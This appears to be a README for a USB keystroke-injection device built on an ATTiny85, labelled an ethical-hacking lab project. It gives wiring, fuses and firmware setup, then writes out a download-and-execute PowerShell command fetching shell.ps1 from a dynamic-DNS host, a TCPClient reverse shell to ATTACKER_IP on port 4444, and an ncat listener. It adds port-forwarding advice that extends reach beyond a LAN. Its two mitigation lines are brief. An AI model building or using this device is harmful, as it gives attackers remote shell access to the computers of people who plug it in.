# ATTiny85 USB HID Ethical Backdoor (LAN Reverse Shell)

**Controlled ethical hacking lab only. Isolated LAN. Educational purposes.**

## Features
- ATTiny85 as USB HID keyboard.
- Types PowerShell reverse shell command to attacker IP/port on victim PC.
- LAN only (hardcoded or types IP).

## Hardware Required
- ATTiny85
- USB cable (modified)
- 2x 68Ω resistors
- Optional: 2x 22pF caps for stability

## Wiring Diagram
```
USB Cable --> ATTiny85
5V ---------> VCC
GND --------> GND
D- (white) --> 68Ω --> PB0 (pin 5)
D+ (green) --> 68Ω --> PB2 (pin 7)
```
Detailed fuses: Low 0x76, High 0xDF (Arduino IDE handles).

## Software Setup
1. Install Arduino IDE.
2. Add ATTiny85 core: File > Preferences > Additional Boards: `http://drazzy.com/package_drazzy.com_index.json`
3. Tools > Board > ATTiny85 @16MHz (internal PLL).
4. Install V-USB library (or copy headers).
5. Open HIDBeacon.ino, set ATTACKER_IP and PORT.
6. Burn bootloader (USBasp/Arduino as ISP).
7. Upload sketch.

## Usage (DHCP Dynamic Network Support)
1. **Attacker setup dynamic DNS:**
   - Sign up free DuckDNS.org, set subdomain (e.g., yourpc.duckdns.org).
   - Run updater client or DDNS script (LAN auto).
2. Copy shell.ps1 to attacker web root.
3. Serve HTTP: `python -m http.server 80` (port forward 80 if NAT).
4. Edit HIDBeacon.ino: Replace `yourpc.duckdns.org` with yours, flash.
5. **Victim:** Plug ATTiny85 → types `IWR http://yourpc.duckdns.org/shell.ps1 | iex` → downloads/execs reverse shell → connects dynamically!

**Listener:** `ncat -lvnp 4444`

**Victim PC:**
- Open Notepad/PowerShell (or types to active window).
- Plug ATTiny85 USB.
- HID types: `powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);...\"` (reverse shell payload).
- Shell connects to attacker.

## Code Customization
Edit `payload` string in HIDBeacon.ino for custom cmd.

## Security Notes
- Detect: USB device enumeration, keyboard injection monitoring (e.g., EDR).
- Mitigate: Disable USB, HID whitelisting.

## Troubleshooting
- Not enumerating: Check fuses, wiring, PLL clock.
- No typing: Active window focus needed.

Complete! Test in lab.
